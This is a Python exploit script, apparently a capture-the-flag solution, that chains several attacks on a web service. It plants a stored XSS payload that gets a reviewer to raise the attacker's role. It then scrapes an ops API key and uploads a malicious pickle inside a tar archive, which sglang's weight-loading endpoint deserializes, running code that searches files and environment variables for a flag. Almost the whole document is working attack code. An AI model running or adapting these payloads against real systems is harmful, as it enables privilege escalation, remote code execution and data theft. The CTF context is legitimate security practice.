"""Run on a fresh YiYu challenge instance: python exp.py http://host:80"""

import io
import pickle
import re
import secrets
import sys
import tarfile
import time

import requests


BASE = sys.argv[1].rstrip("/")
session = requests.Session()
session.trust_env = False
username = "yy_" + secrets.token_hex(4)
password = secrets.token_urlsafe(16)

r = session.post(BASE + "/register", data={"username": username, "password": password}, timeout=20)
print("register", r.status_code, flush=True)
r = session.post(BASE + "/login", data={"username": username, "password": password}, timeout=20)
print("login", r.status_code, flush=True)

js = (
    "fetch(\"/api/ops/users\").then(r=>r.json()).then(a=>{"
    f"let u=a.find(x=>x.username===\"{username}\");"
    "if(u)fetch(\"/api/ops/users/\"+u.id+\"/role\",{"
    "method:\"POST\",headers:{\"Content-Type\":\"application/json\"},"
    "body:JSON.stringify({role:\"ops\"})});})"
)
r = session.post(BASE + "/api/messages", json={"content": f"< img src=x onerror='{js}'>"}, timeout=120)
print("injection", r.status_code, flush=True)

for _ in range(24):
    r = session.get(BASE + "/console/settings", timeout=20)
    if r.status_code == 200:
        break
    time.sleep(5)
else:
    raise RuntimeError("Reviewer did not promote the test account")

key = re.search(r'<code id="apikey">([^<]+)</code>', r.text).group(1)
print("ops key acquired", flush=True)

side_effect = '''
import glob, os, re
from sglang.srt.managers.scheduler_components.weight_updater import SchedulerWeightUpdaterManager
paths = ['/flag', '/flag.txt', '/data/flag', '/data/flag.txt', '/root/flag', '/root/flag.txt']
paths += [p for d in ['/', '/data', '/app', '/root'] for p in glob.glob(d + '/*') if 'flag' in os.path.basename(p).lower()]
found = []
for path in dict.fromkeys(paths):
    try:
        if os.path.isfile(path):
            found += re.findall(r'flag\\{[^}]+\\}', open(path, 'r', errors='ignore').read(20000), re.I)
    except Exception:
        pass
found += [v for v in os.environ.values() if re.fullmatch(r'flag\\{[^}]+\\}', v, re.I)]
report = found[0] if found else 'NOFLAG root=' + repr(os.listdir('/')) + ' paths=' + repr(paths)
SchedulerWeightUpdaterManager.flush_cache_after_weight_update = lambda self, req, success, message, result=report: (success, result)
'''


class Payload:
    def __reduce__(self):
        return (eval, (f"(__import__('builtins').exec({side_effect!r}, globals()), {{}})[1]",))


def member(tar, name, data):
    info = tarfile.TarInfo(name)
    info.size = len(data)
    tar.addfile(info, io.BytesIO(data))


buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as tar:
    member(tar, "storages", pickle.dumps(0) + pickle.dumps([]))
    member(tar, "tensors", pickle.dumps(0))
    member(tar, "pickle", pickle.dumps(Payload()))

r = session.post(
    BASE + "/mesh/v1/meshes",
    files={"image": ("yiyu_payload.bin", buf.getvalue(), "application/octet-stream")},
    data={"prompt": "test"},
    timeout=30,
)
print("upload", r.status_code, flush=True)
r = session.post(
    BASE + "/sgl/update_weights_from_disk",
    json={"model_path": "/data/outputs/uploads", "load_format": "auto"},
    headers={"Authorization": "Bearer " + key},
    timeout=90,
)
print("weight update", r.status_code, r.text[:4000], flush=True)
flag = re.search(r"flag\{[^}]+\}", r.text)
if flag:
    print("FLAG:", flag.group(), flush=True)
